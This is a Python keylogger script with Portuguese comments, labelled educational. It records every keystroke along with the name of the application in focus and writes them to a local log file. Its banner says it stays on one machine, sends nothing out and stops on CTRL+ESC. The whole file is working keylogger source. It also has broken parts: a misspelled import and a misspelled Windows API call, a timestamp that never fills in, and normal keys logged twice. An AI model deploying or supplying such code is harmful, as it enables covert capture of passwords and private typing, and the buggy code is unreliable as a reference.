import os
import datetime
from pynput import keyboard
import psutil
import ctype
import sys
Nome_Arquivo_Log= 'log_keylogger.txt'
Pasta_Script    = os.path.dirname(os.path.abspath(__file__))
Caminho_Log     = os.path.join(Pasta_Script, Nome_Arquivo_Log)

app_atual       = 'Desconhecido'

def banner_educacional():
    print ('\n' + '=' * 60)
    print("  ⚠️   KEYLOGGER EDUCACIONAL — USO DIDÁTICO APENAS   ⚠️")
    print("═" * 60)
    print("  📚 Objetivo : Demonstrar riscos de segurança digital")
    print("  🔒 Alcance  : Apenas esta máquina, sem envio de dados")
    print("  📁 Log salvo: log_keylogger.txt (mesma pasta)")
    print("  🛑 Parar    : Pressione CTRL + ESC")
    print("═" * 60)
    print(f"  ▶ Iniciado em: {datetime.datetime.now().strftime('%d/%m/%Y %H:%M:%S')}")
    print("═" * 60 + "\n")

def obter_app_ativo():
    """Retorna o nome do processo/app que está em foco no momento."""
    try:
        if sys.platform == 'win32':
            import ctypes
            hwnd = ctypes.windll.user32.GetForegroundWindow()
            pid  = ctypes.c_ulong()
            ctypes.windll.user32.GetWindowTrheadProcessId(hwnd,ctypes.byref(pid))
            processo = psutil.Process(pid.value)
            return processo.name().replace('.exe', '')
        else:
            for proc in psutil.process_iter(['pid', 'name', 'status']):
                if proc.info['status'] == psutil.STATUS_RUNNING:
                    return proc.info ['name']
    except Exception:
        pass
    return 'Desconhecido'
def registrar(mensagem: str):
    """
    Imprime a mensagem no terminal com timestamp e salve no arquivo de log
    """
    agora  = datetime.datetime.now().strftime("%H:%M:%S")
    linha  = f'[(agora)] {mensagem}'
    
    # Terminal
    print (linha)
    
    # Arquivo
    with open (Caminho_Log, "a", encoding="utf-8") as f:
        f.write (linha + "\n")

Teclas_Especiais={
    keyboard.Key.space     : "ESPAÇO",
    keyboard.Key.enter     : 'ENTER',
    keyboard.Key.backspace : "BACKSPACE",
    keyboard.Key.tab       : "TAB",
    keyboard.Key.shift     : "SHIFT",
    keyboard.Key.shift_r   : "SHIFT (direiro)",
    keyboard.Key.ctrl_l    : "CTRL (esquerdo)",
    keyboard.Key.ctrl_r    : "CTRL (direito)",
    keyboard.Key.alt_l     : "ALT (esquerdo)",
    keyboard.Key.alt_r     : "ALT (direito)",
    keyboard.Key.caps_lock : "CAPS LOCK",
    keyboard.Key.esc       : "ESC",
    keyboard.Key.delete    : "DELETE",
    keyboard.Key.up        : "↑ (cima)",
    keyboard.Key.down      : "↓ (baixo)",
    keyboard.Key.left      : "← (esquerda)",
    keyboard.Key.right     : "→ (direita)",
    keyboard.Key.home      : "HOME",
    keyboard.Key.end       : "END",
    keyboard.Key.page_up   : "PAGE UP",
    keyboard.Key.page_down : "PAGE DOWN",
    keyboard.Key.f1        : "F1",
    keyboard.Key.f2        : "F2",
    keyboard.Key.f3        : "F3" , 
    keyboard.Key.f4        : "F4",
    keyboard.Key.f5        : "F5" , 
    keyboard.Key.f6        : "F6",
    keyboard.Key.f7        : "F7", 
    keyboard.Key.f8        : "F8",
    keyboard.Key.f9        : "F9",  
    keyboard.Key.f10       : "F10",
    keyboard.Key.f11       : "F11", 
    keyboard.Key.f12       : "F12",
}
#Controle de atalho de parada {CTRL + ESC}
Teclas_Pressionadas = set ()

def ao_pressionar(tecla):
    """Chamado de cada tecla pressionada."""
    global app_atual

    Teclas_Pressionadas.add(tecla)

    #--Verifica atalho de parada: CTRL + ESC ------
    if(keyboard.Key.ctrl_l in Teclas_Pressionadas or keyboard.Key.ctrl_r in Teclas_Pressionadas) and keyboard.Key.esc in Teclas_Pressionadas:
        registrar("🛑 Keylogger encerrado pelo usuário (CTRL + ESC)")
        print("\n" + "═" * 60)
        print("  ✅ Sessão encerrada. Log salvo em:")
        print(f"     {Caminho_Log}")
        print("═" * 60 + "\n")
        return False  # Para o listener
    #---Detecta mudança no aplicativo------
    app_novo = obter_app_ativo()
    if app_novo != app_atual:
        app_atual= app_novo
        registrar(f"📱 App em foco → [{app_atual}]") 
        #---Resgistrar a tecla--------
    if hasattr(tecla, "char")and tecla.char is not None:
        #Tecla comum (letra, número, simbolo)
        registrar(f"⌨️  Tecla normal   → '{tecla.char}'   | App: {app_atual}")
        registrar(f"⌨️  Tecla normal   → '{tecla.char}'   | App: {app_atual}")
    else:
        # Tecla especial
        nome = Teclas_Especiais.get(tecla, str(tecla).replace("Key.", "").upper())
        registrar(f"🔑 Tecla especial → [{nome}]   | App: {app_atual}")


def ao_soltar(tecla):
    """Remove a tecla do set quando solta (para atalhos combinados)."""
    Teclas_Pressionadas.discard(tecla)

if __name__ == "__main__":
    banner_educacional()

    # Cria/limpa o arquivo de log com cabeçalho
    with open(Caminho_Log, "w", encoding="utf-8") as f:
        f.write("=" * 60 + "\n")
        f.write("  LOG — KEYLOGGER EDUCACIONAL\n")
        f.write(f"  Sessão: {datetime.datetime.now().strftime('%d/%m/%Y %H:%M:%S')}\n")
        f.write("=" * 60 + "\n\n")

    # Inicia o listener (bloqueante até retornar False)
    with keyboard.Listener(
        on_press   = ao_pressionar,
        on_release = ao_soltar
    ) as listener:
        listener.join()






